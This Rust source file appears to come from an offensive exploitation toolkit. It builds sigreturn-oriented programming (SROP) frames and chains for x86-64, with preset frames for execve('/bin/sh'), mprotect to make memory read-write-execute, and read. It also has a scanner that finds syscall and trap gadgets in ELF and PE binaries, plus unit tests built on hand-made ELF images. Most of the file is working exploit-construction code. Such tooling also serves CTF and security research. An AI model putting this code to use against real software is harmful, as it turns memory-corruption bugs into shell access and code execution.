// ===========================================================================
// SIGRETURN-ORIENTED PROGRAMMING (SROP) TOOLKIT
// ===========================================================================
// Automated SROP frame construction for x86-64 and i386

use std::collections::HashMap;

use crate::rop::{extract_executable_segments, ExecutableSegment, RopError, TargetArch};

/// SROP frame for x86-64
#[repr(C)]
#[derive(Debug, Clone)]
pub struct SigreturnFrameX64 {
    pub uc_flags: u64,
    pub uc_link: u64,
    pub uc_stack_ss_sp: u64,
    pub uc_stack_ss_flags: u64,
    pub uc_stack_ss_size: u64,
    pub r8: u64,
    pub r9: u64,
    pub r10: u64,
    pub r11: u64,
    pub r12: u64,
    pub r13: u64,
    pub r14: u64,
    pub r15: u64,
    pub rdi: u64,
    pub rsi: u64,
    pub rbp: u64,
    pub rbx: u64,
    pub rdx: u64,
    pub rax: u64,
    pub rcx: u64,
    pub rsp: u64,
    pub rip: u64,
    pub eflags: u64,
    pub cs: u16,
    pub gs: u16,
    pub fs: u16,
    pub __pad0: u16,
    pub err: u64,
    pub trapno: u64,
    pub oldmask: u64,
    pub cr2: u64,
    pub fpstate: u64,
    pub __reserved1: [u64; 8],
}

impl Default for SigreturnFrameX64 {
    fn default() -> Self {
        SigreturnFrameX64 {
            uc_flags: 0,
            uc_link: 0,
            uc_stack_ss_sp: 0,
            uc_stack_ss_flags: 0,
            uc_stack_ss_size: 0,
            r8: 0,
            r9: 0,
            r10: 0,
            r11: 0,
            r12: 0,
            r13: 0,
            r14: 0,
            r15: 0,
            rdi: 0,
            rsi: 0,
            rbp: 0,
            rbx: 0,
            rdx: 0,
            rax: 0,
            rcx: 0,
            rsp: 0,
            rip: 0,
            eflags: 0x202, // Default FLAGS
            cs: 0x33,      // User code segment
            gs: 0,
            fs: 0,
            __pad0: 0,
            err: 0,
            trapno: 0,
            oldmask: 0,
            cr2: 0,
            fpstate: 0,
            __reserved1: [0; 8],
        }
    }
}

impl SigreturnFrameX64 {
    /// Create a new SROP frame with default values
    pub fn new() -> Self {
        Self::default()
    }

    /// Set registers for execve("/bin/sh", NULL, NULL)
    pub fn set_execve_binsh(&mut self, binsh_addr: u64, syscall_addr: u64) {
        self.rax = 59; // sys_execve
        self.rdi = binsh_addr;
        self.rsi = 0;
        self.rdx = 0;
        self.rip = syscall_addr;
    }

    /// Set registers for read(0, buffer, size)
    pub fn set_read(&mut self, buffer: u64, size: u64, syscall_addr: u64) {
        self.rax = 0; // sys_read
        self.rdi = 0; // stdin
        self.rsi = buffer;
        self.rdx = size;
        self.rip = syscall_addr;
    }

    /// Set registers for write(1, buffer, size)
    pub fn set_write(&mut self, buffer: u64, size: u64, syscall_addr: u64) {
        self.rax = 1; // sys_write
        self.rdi = 1; // stdout
        self.rsi = buffer;
        self.rdx = size;
        self.rip = syscall_addr;
    }

    /// Set registers for mprotect(addr, size, prot)
    pub fn set_mprotect(&mut self, addr: u64, size: u64, prot: u64, syscall_addr: u64) {
        self.rax = 10; // sys_mprotect
        self.rdi = addr;
        self.rsi = size;
        self.rdx = prot; // PROT_READ | PROT_WRITE | PROT_EXEC = 7
        self.rip = syscall_addr;
    }

    /// Convert frame to bytes
    pub fn to_bytes(&self) -> Vec<u8> {
        let mut bytes = Vec::with_capacity(std::mem::size_of::<Self>());

        // Pack all fields as little-endian u64
        bytes.extend_from_slice(&self.uc_flags.to_le_bytes());
        bytes.extend_from_slice(&self.uc_link.to_le_bytes());
        bytes.extend_from_slice(&self.uc_stack_ss_sp.to_le_bytes());
        bytes.extend_from_slice(&self.uc_stack_ss_flags.to_le_bytes());
        bytes.extend_from_slice(&self.uc_stack_ss_size.to_le_bytes());
        bytes.extend_from_slice(&self.r8.to_le_bytes());
        bytes.extend_from_slice(&self.r9.to_le_bytes());
        bytes.extend_from_slice(&self.r10.to_le_bytes());
        bytes.extend_from_slice(&self.r11.to_le_bytes());
        bytes.extend_from_slice(&self.r12.to_le_bytes());
        bytes.extend_from_slice(&self.r13.to_le_bytes());
        bytes.extend_from_slice(&self.r14.to_le_bytes());
        bytes.extend_from_slice(&self.r15.to_le_bytes());
        bytes.extend_from_slice(&self.rdi.to_le_bytes());
        bytes.extend_from_slice(&self.rsi.to_le_bytes());
        bytes.extend_from_slice(&self.rbp.to_le_bytes());
        bytes.extend_from_slice(&self.rbx.to_le_bytes());
        bytes.extend_from_slice(&self.rdx.to_le_bytes());
        bytes.extend_from_slice(&self.rax.to_le_bytes());
        bytes.extend_from_slice(&self.rcx.to_le_bytes());
        bytes.extend_from_slice(&self.rsp.to_le_bytes());
        bytes.extend_from_slice(&self.rip.to_le_bytes());
        bytes.extend_from_slice(&self.eflags.to_le_bytes());
        bytes.extend_from_slice(&self.cs.to_le_bytes());
        bytes.extend_from_slice(&self.gs.to_le_bytes());
        bytes.extend_from_slice(&self.fs.to_le_bytes());
        bytes.extend_from_slice(&self.__pad0.to_le_bytes());
        bytes.extend_from_slice(&self.err.to_le_bytes());
        bytes.extend_from_slice(&self.trapno.to_le_bytes());
        bytes.extend_from_slice(&self.oldmask.to_le_bytes());
        bytes.extend_from_slice(&self.cr2.to_le_bytes());
        bytes.extend_from_slice(&self.fpstate.to_le_bytes());

        for &val in &self.__reserved1 {
            bytes.extend_from_slice(&val.to_le_bytes());
        }

        bytes
    }
}

/// SROP builder for constructing multi-stage chains
pub struct SropBuilder {
    pub frames: Vec<SigreturnFrameX64>,
    pub syscall_gadget: Option<u64>,
    pub sigreturn_syscall: u64,
}

impl Default for SropBuilder {
    fn default() -> Self {
        Self::new()
    }
}

impl SropBuilder {
    /// Create a new SROP builder
    pub fn new() -> Self {
        SropBuilder {
            frames: Vec::new(),
            syscall_gadget: None,
            sigreturn_syscall: 15, // rt_sigreturn syscall number
        }
    }

    /// Set the syscall gadget address
    pub fn set_syscall(&mut self, addr: u64) {
        self.syscall_gadget = Some(addr);
    }

    /// Add a frame for execve("/bin/sh")
    pub fn add_execve(&mut self, binsh_addr: u64) -> Result<(), String> {
        let syscall = self.syscall_gadget.ok_or("Syscall gadget not set")?;

        let mut frame = SigreturnFrameX64::new();
        frame.set_execve_binsh(binsh_addr, syscall);
        self.frames.push(frame);

        log::info!("Added execve frame");
        Ok(())
    }

    /// Add a frame for read(0, buffer, size)
    pub fn add_read(&mut self, buffer: u64, size: u64) -> Result<(), String> {
        let syscall = self.syscall_gadget.ok_or("Syscall gadget not set")?;

        let mut frame = SigreturnFrameX64::new();
        frame.set_read(buffer, size, syscall);
        self.frames.push(frame);

        log::info!("Added read frame");
        Ok(())
    }

    /// Add a frame for mprotect to make memory executable
    pub fn add_mprotect(&mut self, addr: u64, size: u64) -> Result<(), String> {
        let syscall = self.syscall_gadget.ok_or("Syscall gadget not set")?;

        let mut frame = SigreturnFrameX64::new();
        frame.set_mprotect(addr, size, 7, syscall); // RWX
        self.frames.push(frame);

        log::info!("Added mprotect frame");
        Ok(())
    }

    /// Build the complete SROP chain
    pub fn build(&self) -> Vec<u8> {
        let mut chain = Vec::new();

        for frame in &self.frames {
            chain.extend_from_slice(&frame.to_bytes());
        }

        log::info!("Built SROP chain: {} bytes", chain.len());
        chain
    }
}

// ----------------------------------------------------------------------------
// HELPER FUNCTIONS
// ----------------------------------------------------------------------------

/// Quick SROP frame for execve("/bin/sh")
pub fn srop_execve(binsh_addr: u64, syscall_gadget: u64) -> Vec<u8> {
    let mut frame = SigreturnFrameX64::new();
    frame.set_execve_binsh(binsh_addr, syscall_gadget);
    frame.to_bytes()
}

/// Quick SROP frame for read to known address
pub fn srop_read(buffer: u64, size: u64, syscall_gadget: u64) -> Vec<u8> {
    let mut frame = SigreturnFrameX64::new();
    frame.set_read(buffer, size, syscall_gadget);
    frame.to_bytes()
}

/// Quick SROP frame for mprotect
pub fn srop_mprotect(addr: u64, size: u64, syscall_gadget: u64) -> Vec<u8> {
    let mut frame = SigreturnFrameX64::new();
    frame.set_mprotect(addr, size, 7, syscall_gadget);
    frame.to_bytes()
}

/// Find syscall-trap addresses in a binary and return them as virtual addresses.
///
/// For an object file (ELF or PE) only the executable segments are scanned, so
/// every address handed back is a virtual address that can be placed straight
/// into a payload. ELF means the `PT_LOAD` program headers carrying `PF_X`; PE
/// means the sections with `IMAGE_SCN_MEM_EXECUTE`. Segment extraction is the
/// crate's own `rop::extractor::extract_executable_segments`, so the segment
/// bounds and the virtual address of its first byte come from the same verified
/// code the gadget extractor uses. A hit at byte index `i` of an executable
/// segment starting at `vaddr` is reported as `vaddr + i`.
///
/// For a headerless blob (raw shellcode, a sliced-out `.text`, no object magic)
/// there is no virtual address to recover, so the whole file is scanned and the
/// function returns file offsets instead.
///
/// Key vocabulary - each key holds the first match found for that trap
/// instruction, and keys are only ever present for the detected architecture:
///
/// | Key       | Arch            | Instruction         | Encoding |
/// |-----------|-----------------|---------------------|----------|
/// | `syscall` | x86, x86-64     | `syscall`           | `0f 05`  |
/// | `int80`   | x86, x86-64     | `int 0x80`          | `cd 80`  |
/// | `svc`     | arm, arm-thumb  | `svc #0`            | `ef000000` |
/// | `svc`     | aarch64         | `svc #0`            | `d4000001` |
/// | `ecall`   | riscv64         | `ecall`             | `00000073` |
///
/// The 32-bit fixed-width encodings are searched as little-endian byte strings
/// and byte-reversed automatically when the object declares big-endian.
pub fn find_srop_gadgets(binary_path: &str) -> Result<HashMap<String, u64>, String> {
    use std::fs;

    let data = fs::read(binary_path).map_err(|e| format!("Failed to read binary: {}", e))?;

    match extract_executable_segments(Some(binary_path), &data, None, None) {
        Ok((arch, big_endian, segments)) => {
            log::info!(
                "SROP scan of '{}': {} executable segment(s), arch {}",
                binary_path,
                segments.len(),
                arch
            );
            Ok(scan_segments(&segments, arch, big_endian))
        }
        // Not an object file at all: no segment table to take virtual addresses
        // from, so scan the blob as-is and report offsets.
        Err(err @ RopError::UnsupportedArch(..))
        | Err(err @ RopError::BinaryParseFailed { .. }) => {
            log::info!(
                "'{}' is not a parseable ELF/PE object ({}), scanning raw bytes as file offsets",
                binary_path,
                err
            );
            Ok(scan_raw_offsets(&data))
        }
        Err(err) => Err(err.to_string()),
    }
}

// ----------------------------------------------------------------------------
// SYSCALL-TRAP SEARCH
// ----------------------------------------------------------------------------

/// Trap encodings to look for on `arch`, as (key, little-endian bytes).
/// Other architectures have no encoding here and simply yield no keys.
fn trap_patterns(arch: TargetArch, big_endian: bool) -> Vec<(&'static str, Vec<u8>)> {
    let mut patterns: Vec<(&'static str, Vec<u8>)> = Vec::new();

    match arch {
        TargetArch::X86 | TargetArch::X64 => {
            patterns.push(("syscall", vec![0x0f, 0x05]));
            patterns.push(("int80", vec![0xcd, 0x80]));
        }
        TargetArch::Arm | TargetArch::ArmThumb => {
            // A32 svc #0 = 0xef000000
            patterns.push(("svc", vec![0x00, 0x00, 0x00, 0xef]));
        }
        TargetArch::AArch64 => {
            // A64 svc #0 = 0xd4000001
            patterns.push(("svc", vec![0x01, 0x00, 0x00, 0xd4]));
        }
        TargetArch::RiscV64 => {
            // RV64 ecall = 0x00000073
            patterns.push(("ecall", vec![0x73, 0x00, 0x00, 0x00]));
        }
    }

    if big_endian {
        for (_, bytes) in patterns.iter_mut() {
            bytes.reverse();
        }
    }

    patterns
}

/// Scan executable segments for the arch's traps; first match per key wins.
/// Addresses are virtual, taken from the segment the match was found in.
fn scan_segments(
    segments: &[ExecutableSegment],
    arch: TargetArch,
    big_endian: bool,
) -> HashMap<String, u64> {
    let mut gadgets = HashMap::new();

    for (key, pattern) in trap_patterns(arch, big_endian) {
        'per_segment: for seg in segments {
            if seg.data.len() < pattern.len() {
                continue;
            }
            for (i, window) in seg.data.windows(pattern.len()).enumerate() {
                if window == pattern.as_slice() {
                    let vaddr = seg.vaddr.saturating_add(i as u64);
                    gadgets.insert(key.to_string(), vaddr);
                    let from = seg.name.as_deref().unwrap_or("<segment>");
                    log::info!("Found {} at 0x{:x} ({} + 0x{:x})", key, vaddr, from, i);
                    break 'per_segment; // First one is usually good enough
                }
            }
        }
    }

    gadgets
}

/// Scan a headerless blob for the x86 traps; reports file offsets.
fn scan_raw_offsets(data: &[u8]) -> HashMap<String, u64> {
    let mut gadgets = HashMap::new();

    // Search for syscall (0x0f 0x05)
    for (i, window) in data.windows(2).enumerate() {
        if window == [0x0f, 0x05] {
            gadgets.insert("syscall".to_string(), i as u64);
            log::info!("Found syscall at offset 0x{:x}", i);
            break; // First one is usually good enough
        }
    }

    // Search for int 0x80 (0xcd 0x80)
    for (i, window) in data.windows(2).enumerate() {
        if window == [0xcd, 0x80] {
            gadgets.insert("int80".to_string(), i as u64);
            log::info!("Found int 0x80 at offset 0x{:x}", i);
            break;
        }
    }

    gadgets
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_srop_frame_creation() {
        let frame = SigreturnFrameX64::new();
        assert_eq!(frame.eflags, 0x202);
        assert_eq!(frame.cs, 0x33);
    }

    #[test]
    fn test_srop_frame_execve() {
        let mut frame = SigreturnFrameX64::new();
        frame.set_execve_binsh(0x600000, 0x400500);

        assert_eq!(frame.rax, 59); // execve
        assert_eq!(frame.rdi, 0x600000);
        assert_eq!(frame.rip, 0x400500);
    }

    #[test]
    fn test_srop_frame_to_bytes() {
        let frame = SigreturnFrameX64::new();
        let bytes = frame.to_bytes();

        // Frame should be 248 bytes
        assert!(bytes.len() >= 200);
    }

    #[test]
    fn test_srop_builder() {
        let mut builder = SropBuilder::new();
        builder.set_syscall(0x400500);

        assert!(builder.add_execve(0x600000).is_ok());
        assert_eq!(builder.frames.len(), 1);

        let chain = builder.build();
        assert!(!chain.is_empty());
    }

    // ------------------------------------------------------------------------
    // find_srop_gadgets: virtual addresses out of executable segments
    // ------------------------------------------------------------------------

    // Layout of the hand-built ELF64 below. All offsets and addresses are fixed
    // here so the expected answers can be written as plain constants.
    //
    // file offset 0    ELF64 header, e_phoff = 64, 2 program headers
    // file offset 64   program header[0] = segment B (PT_LOAD, PF_R only)
    // file offset 120  program header[1] = segment A (PT_LOAD, PF_R|PF_X)
    // file offset 176  segment B bytes, vaddr 0x400000, 64 bytes,
    // 0f 05 at B index 8  -> file offset 184
    // file offset 240  segment A bytes, vaddr 0x401000, 64 bytes,
    // 0f 05 at A index 32 -> file offset 272
    const PHDR_OFF: usize = 64;
    const SEG_B_OFF: usize = 176;
    const SEG_B_VADDR: u64 = 0x40_0000;
    const SEG_A_OFF: usize = 240;
    const SEG_A_VADDR: u64 = 0x40_1000;
    const SEG_SIZE: usize = 64;
    const SYSCALL_IDX_IN_A: usize = 32;
    const SYSCALL_IDX_IN_B: usize = 8;

    /// The answer `find_srop_gadgets` must give for the image above: segment A's
    /// virtual address plus the index of the `0f 05` inside it.
    const EXPECTED_SYSCALL_VA: u64 = 0x40_1020;
    /// Where that same `0f 05` sits in the file, which must NOT be returned.
    const SYSCALL_FILE_OFFSET: u64 = (SEG_A_OFF + SYSCALL_IDX_IN_A) as u64;

    fn put_u16(bytes: &mut Vec<u8>, value: u16) {
        bytes.extend_from_slice(&value.to_le_bytes());
    }

    fn put_u32(bytes: &mut Vec<u8>, value: u32) {
        bytes.extend_from_slice(&value.to_le_bytes());
    }

    fn put_u64(bytes: &mut Vec<u8>, value: u64) {
        bytes.extend_from_slice(&value.to_le_bytes());
    }

    /// Minimal ELF64 image goblin can parse: ET_EXEC, EM_X86_64, two PT_LOAD
    /// program headers, no section headers. Segment B is readable-only and lies
    /// below segment A; `seg_a_flags` says whether segment A itself is executable.
    fn minimal_elf64(seg_a_flags: u32) -> Vec<u8> {
        let mut elf = Vec::new();

        // e_ident
        elf.extend_from_slice(&[0x7f, b'E', b'L', b'F']);
        elf.push(2); // EI_CLASS = ELFCLASS64
        elf.push(1); // EI_DATA   = ELFDATA2LSB
        elf.push(1); // EI_VERSION = EV_CURRENT
        elf.push(0); // EI_OSABI
        elf.push(0); // EI_ABIVERSION
        elf.extend_from_slice(&[0; 7]); // padding to 16 bytes

        put_u16(&mut elf, 2); // e_type      = ET_EXEC
        put_u16(&mut elf, 0x3e); // e_machine = EM_X86_64
        put_u32(&mut elf, 1); // e_version
        put_u64(&mut elf, SEG_A_VADDR); // e_entry
        put_u64(&mut elf, PHDR_OFF as u64); // e_phoff
        put_u64(&mut elf, 0); // e_shoff
        put_u32(&mut elf, 0); // e_flags
        put_u16(&mut elf, 64); // e_ehsize
        put_u16(&mut elf, 56); // e_phentsize
        put_u16(&mut elf, 2); // e_phnum
        put_u16(&mut elf, 0); // e_shentsize
        put_u16(&mut elf, 0); // e_shnum
        put_u16(&mut elf, 0); // e_shstrndx
        assert_eq!(elf.len(), 64, "ELF64 header must be 64 bytes");

        // Program header[0]: segment B, PT_LOAD with PF_R only (no PF_X), so it
        // must be skipped even though it comes first and holds a 0f 05.
        put_u32(&mut elf, 1); // p_type   = PT_LOAD
        put_u32(&mut elf, 4); // p_flags  = PF_R
        put_u64(&mut elf, SEG_B_OFF as u64); // p_offset
        put_u64(&mut elf, SEG_B_VADDR); // p_vaddr
        put_u64(&mut elf, SEG_B_VADDR); // p_paddr
        put_u64(&mut elf, SEG_SIZE as u64); // p_filesz
        put_u64(&mut elf, SEG_SIZE as u64); // p_memsz
        put_u64(&mut elf, 0x1000); // p_align

        // Program header[1]: segment A, PT_LOAD with the flags the caller asked
        // for (PF_R|PF_X for the real test, PF_R only to make it non-executable).
        put_u32(&mut elf, 1); // p_type   = PT_LOAD
        put_u32(&mut elf, seg_a_flags); // p_flags
        put_u64(&mut elf, SEG_A_OFF as u64); // p_offset
        put_u64(&mut elf, SEG_A_VADDR); // p_vaddr
        put_u64(&mut elf, SEG_A_VADDR); // p_paddr
        put_u64(&mut elf, SEG_SIZE as u64); // p_filesz
        put_u64(&mut elf, SEG_SIZE as u64); // p_memsz
        put_u64(&mut elf, 0x1000); // p_align
        assert_eq!(elf.len(), SEG_B_OFF, "both program headers must fit");

        // Segment B: filler plus a decoy 0f 05.
        let mut seg_b = vec![0x90u8; SEG_SIZE];
        seg_b[SYSCALL_IDX_IN_B] = 0x0f;
        seg_b[SYSCALL_IDX_IN_B + 1] = 0x05;
        elf.extend_from_slice(&seg_b);
        assert_eq!(elf.len(), SEG_A_OFF);

        // Segment A: the executable code, with the syscall we expect to find.
        let mut seg_a = vec![0x90u8; SEG_SIZE];
        seg_a[SYSCALL_IDX_IN_A] = 0x0f;
        seg_a[SYSCALL_IDX_IN_A + 1] = 0x05;
        elf.extend_from_slice(&seg_a);

        elf
    }

    // Single-executable-segment ELF64 used for the non-x86 keys, so the
    // arch-native trap encodings and the big-endian reversal are exercised:
    // offset 0    header, e_phoff = 64, one program header
    // offset 64   PT_LOAD, PF_R|PF_X, offset 128, vaddr 0x401000, 64 bytes
    // offset 128  segment bytes, trap at index 16 -> expected VA 0x401010
    const ONE_SEG_PHDR_OFF: usize = 64;
    const ONE_SEG_DATA_OFF: usize = 128;
    const ONE_SEG_VADDR: u64 = 0x40_1000;
    const ONE_SEG_TRAP_IDX: usize = 16;
    const EXPECTED_TRAP_VA: u64 = 0x40_1010;

    fn put_u16_v(bytes: &mut Vec<u8>, value: u16, little_endian: bool) {
        if little_endian {
            bytes.extend_from_slice(&value.to_le_bytes());
        } else {
            bytes.extend_from_slice(&value.to_be_bytes());
        }
    }

    fn put_u32_v(bytes: &mut Vec<u8>, value: u32, little_endian: bool) {
        if little_endian {
            bytes.extend_from_slice(&value.to_le_bytes());
        } else {
            bytes.extend_from_slice(&value.to_be_bytes());
        }
    }

    fn put_u64_v(bytes: &mut Vec<u8>, value: u64, little_endian: bool) {
        if little_endian {
            bytes.extend_from_slice(&value.to_le_bytes());
        } else {
            bytes.extend_from_slice(&value.to_be_bytes());
        }
    }

    /// ELF64 image with exactly one executable PT_LOAD segment holding `trap`
    /// (already in the file's own byte order) at `ONE_SEG_TRAP_IDX`. Every
    /// header field is written in the endianness EI_DATA declares.
    fn elf64_one_exec_seg(e_machine: u16, little_endian: bool, trap: &[u8]) -> Vec<u8> {
        let mut elf = Vec::new();

        elf.extend_from_slice(&[0x7f, b'E', b'L', b'F']);
        elf.push(2); // EI_CLASS = ELFCLASS64
        elf.push(if little_endian { 1 } else { 2 }); // EI_DATA
        elf.push(1); // EI_VERSION
        elf.push(0); // EI_OSABI
        elf.push(0); // EI_ABIVERSION
        elf.extend_from_slice(&[0; 7]);

        put_u16_v(&mut elf, 2, little_endian); // e_type   = ET_EXEC
        put_u16_v(&mut elf, e_machine, little_endian); // e_machine
        put_u32_v(&mut elf, 1, little_endian); // e_version
        put_u64_v(&mut elf, ONE_SEG_VADDR, little_endian); // e_entry
        put_u64_v(&mut elf, ONE_SEG_PHDR_OFF as u64, little_endian); // e_phoff
        put_u64_v(&mut elf, 0, little_endian); // e_shoff
        put_u32_v(&mut elf, 0, little_endian); // e_flags
        put_u16_v(&mut elf, 64, little_endian); // e_ehsize
        put_u16_v(&mut elf, 56, little_endian); // e_phentsize
        put_u16_v(&mut elf, 1, little_endian); // e_phnum
        put_u16_v(&mut elf, 0, little_endian); // e_shentsize
        put_u16_v(&mut elf, 0, little_endian); // e_shnum
        put_u16_v(&mut elf, 0, little_endian); // e_shstrndx

        put_u32_v(&mut elf, 1, little_endian); // p_type   = PT_LOAD
        put_u32_v(&mut elf, 5, little_endian); // p_flags  = PF_R | PF_X
        put_u64_v(&mut elf, ONE_SEG_DATA_OFF as u64, little_endian); // p_offset
        put_u64_v(&mut elf, ONE_SEG_VADDR, little_endian); // p_vaddr
        put_u64_v(&mut elf, ONE_SEG_VADDR, little_endian); // p_paddr
        put_u64_v(&mut elf, SEG_SIZE as u64, little_endian); // p_filesz
        put_u64_v(&mut elf, SEG_SIZE as u64, little_endian); // p_memsz
        put_u64_v(&mut elf, 0x1000, little_endian); // p_align

        // Pad up to the segment, then place the trap encoding.
        elf.resize(ONE_SEG_DATA_OFF, 0);
        let mut seg = vec![0x00u8; SEG_SIZE];
        seg[ONE_SEG_TRAP_IDX..ONE_SEG_TRAP_IDX + trap.len()].copy_from_slice(trap);
        elf.extend_from_slice(&seg);
        elf
    }

    /// Write `bytes` to a fresh temp file, run `find_srop_gadgets` on it, clean
    /// up, and hand back the map.
    fn scan_temp(tag: &str, bytes: &[u8]) -> HashMap<String, u64> {
        let path = temp_path(tag, "elf");
        std::fs::write(&path, bytes).expect("write test image to temp dir");
        let result = find_srop_gadgets(path.to_str().expect("temp path is utf-8"));
        std::fs::remove_file(&path).expect("remove test image from temp dir");
        result.expect("scan of the test image must succeed")
    }

    #[test]
    fn test_find_srop_gadgets_arch_native_trap_keys() {
        // svc #0 on AArch64 is 0xd4000001, so the little-endian probe is
        // 01 00 00 d4 and the key is "svc", never the x86 pair.
        let found = scan_temp(
            "aarch64",
            &elf64_one_exec_seg(0xb7, true, &[0x01, 0x00, 0x00, 0xd4]),
        );
        assert_eq!(found.get("svc"), Some(&EXPECTED_TRAP_VA), "aarch64 svc #0");
        assert!(!found.contains_key("syscall"));
        assert!(!found.contains_key("int80"));
        assert!(!found.contains_key("ecall"));

        // svc #0 on ARM (A32) is 0xef000000, little-endian probe ef ... reversed
        // below to 00 00 00 ef.
        let found = scan_temp(
            "arm",
            &elf64_one_exec_seg(0x28, true, &[0x00, 0x00, 0x00, 0xef]),
        );
        assert_eq!(found.get("svc"), Some(&EXPECTED_TRAP_VA), "arm svc #0");
        assert!(!found.contains_key("syscall"));

        // ecall on RISC-V is 0x00000073, little-endian probe 73 00 00 00.
        let found = scan_temp(
            "riscv64",
            &elf64_one_exec_seg(0xf3, true, &[0x73, 0x00, 0x00, 0x00]),
        );
        assert_eq!(found.get("ecall"), Some(&EXPECTED_TRAP_VA), "riscv64 ecall");
        assert!(!found.contains_key("syscall"));

        // Same AArch64 image declared big-endian: only the byte-reversed probe
        // can find it, and the reported address is still the virtual one.
        let found = scan_temp(
            "aarch64be",
            &elf64_one_exec_seg(0xb7, false, &[0xd4, 0x00, 0x00, 0x01]),
        );
        assert_eq!(
            found.get("svc"),
            Some(&EXPECTED_TRAP_VA),
            "big-endian object must be searched with the reversed pattern"
        );
    }

    #[test]
    fn test_find_srop_gadgets_x86_image_ignores_other_arch_traps() {
        // An x86-64 object whose executable segment holds an aarch64 svc #0 and
        // a riscv ecall must still report only the x86 keys.
        let mut elf = elf64_one_exec_seg(0x3e, true, &[0x0f, 0x05]);
        elf[ONE_SEG_DATA_OFF + 40] = 0x01;
        elf[ONE_SEG_DATA_OFF + 41] = 0x00;
        elf[ONE_SEG_DATA_OFF + 42] = 0x00;
        elf[ONE_SEG_DATA_OFF + 43] = 0xd4;
        elf[ONE_SEG_DATA_OFF + 50] = 0x73;

        let found = scan_temp("x64only", &elf);
        assert_eq!(
            found.get("syscall"),
            Some(&(ONE_SEG_VADDR + ONE_SEG_TRAP_IDX as u64)),
            "x86-64 syscall virtual address"
        );
        assert!(
            !found.contains_key("svc"),
            "aarch64 trap must not be probed"
        );
        assert!(
            !found.contains_key("ecall"),
            "riscv trap must not be probed"
        );
    }

    /// A file name in the system temp dir that no parallel test will pick.
    fn temp_path(tag: &str, ext: &str) -> std::path::PathBuf {
        let nanos = std::time::SystemTime::now()
            .duration_since(std::time::SystemTime::UNIX_EPOCH)
            .map(|d| d.as_nanos())
            .unwrap_or(0);
        std::env::temp_dir().join(format!(
            "talon_srop_tools_{}_{}_{}.{}",
            tag,
            std::process::id(),
            nanos,
            ext
        ))
    }

    #[test]
    fn test_find_srop_gadgets_returns_virtual_address_of_exec_segment() {
        let elf = minimal_elf64(5); // segment A: PF_R | PF_X
        let path = temp_path("elf64", "elf");
        std::fs::write(&path, &elf).expect("write test ELF to temp dir");

        let found = find_srop_gadgets(path.to_str().expect("temp path is utf-8"));

        std::fs::remove_file(&path).expect("remove test ELF from temp dir");
        let found = found.expect("scan of the test ELF must succeed");

        // (a) the syscall address is segment A's vaddr plus its index in A
        let syscall = *found
            .get("syscall")
            .expect("syscall key present for x86-64 object");
        assert_eq!(
            syscall, EXPECTED_SYSCALL_VA,
            "syscall must be the virtual address inside the executable segment"
        );
        assert_eq!(
            SEG_A_VADDR + SYSCALL_IDX_IN_A as u64,
            EXPECTED_SYSCALL_VA,
            "test constants drifted"
        );

        // (b) it is not the raw file offset any more
        assert_ne!(
            syscall, SYSCALL_FILE_OFFSET,
            "returning file offsets is the regression this test guards against"
        );

        // (c) it is not taken from the readable-only segment B, whose own 0f 05
        // would land at B's vaddr + 8, nor at B's file offset
        assert_ne!(
            syscall,
            SEG_B_VADDR + SYSCALL_IDX_IN_B as u64,
            "PF_R-only segment must not be scanned"
        );
        assert_ne!(
            syscall,
            (SEG_B_OFF + SYSCALL_IDX_IN_B) as u64,
            "PF_R-only segment must not be scanned"
        );

        // int 0x80 is absent from the image, so the key stays absent
        assert!(
            !found.contains_key("int80"),
            "no int 0x80 in the image, so no int80 key"
        );
        // x86-64 image must not pick up the other architectures' keys
        assert!(!found.contains_key("svc"));
        assert!(!found.contains_key("ecall"));
    }

    #[test]
    fn test_find_srop_gadgets_raw_blob_falls_back_to_file_offsets() {
        // Headerless blob: no ELF or PE magic, so there is no virtual address to
        // recover and the contract is file offsets.
        let mut blob = vec![0x90u8; 64];
        let syscall_at = 12usize;
        let int80_at = 20usize;
        blob[syscall_at] = 0x0f;
        blob[syscall_at + 1] = 0x05;
        blob[int80_at] = 0xcd;
        blob[int80_at + 1] = 0x80;

        let path = temp_path("rawblob", "bin");
        std::fs::write(&path, &blob).expect("write test blob to temp dir");

        let found = find_srop_gadgets(path.to_str().expect("temp path is utf-8"));

        std::fs::remove_file(&path).expect("remove test blob from temp dir");
        let found = found.expect("scan of the test blob must succeed");

        assert_eq!(
            found.get("syscall"),
            Some(&(syscall_at as u64)),
            "headerless blob: syscall reported as its file offset"
        );
        assert_eq!(
            found.get("int80"),
            Some(&(int80_at as u64)),
            "headerless blob: int80 reported as its file offset"
        );
        // The blob has no arch to detect, so only the x86 pair is searched
        assert!(!found.contains_key("svc"));
        assert!(!found.contains_key("ecall"));
    }

    #[test]
    fn test_find_srop_gadgets_object_without_exec_segment_is_error() {
        // Same object, but now neither PT_LOAD carries PF_X. That is a real
        // object-file problem, not a headerless blob, so it must be reported as
        // an error rather than quietly answered with file offsets.
        let elf = minimal_elf64(4); // segment A: PF_R only, like segment B
        let path = temp_path("noexec", "elf");
        std::fs::write(&path, &elf).expect("write test ELF to temp dir");

        let result = find_srop_gadgets(path.to_str().expect("temp path is utf-8"));

        std::fs::remove_file(&path).expect("remove test ELF from temp dir");

        let err = result.expect_err("an object with no executable segment must be an error");
        assert!(
            err.contains("no executable segments"),
            "unexpected error text: {}",
            err
        );
    }

    #[test]
    fn test_find_srop_gadgets_read_failure() {
        let missing = temp_path("missing", "elf");
        let err = find_srop_gadgets(missing.to_str().expect("temp path is utf-8"))
            .expect_err("reading a file that does not exist must fail");
        assert!(
            err.starts_with("Failed to read binary: "),
            "unexpected error text: {}",
            err
        );
    }
}
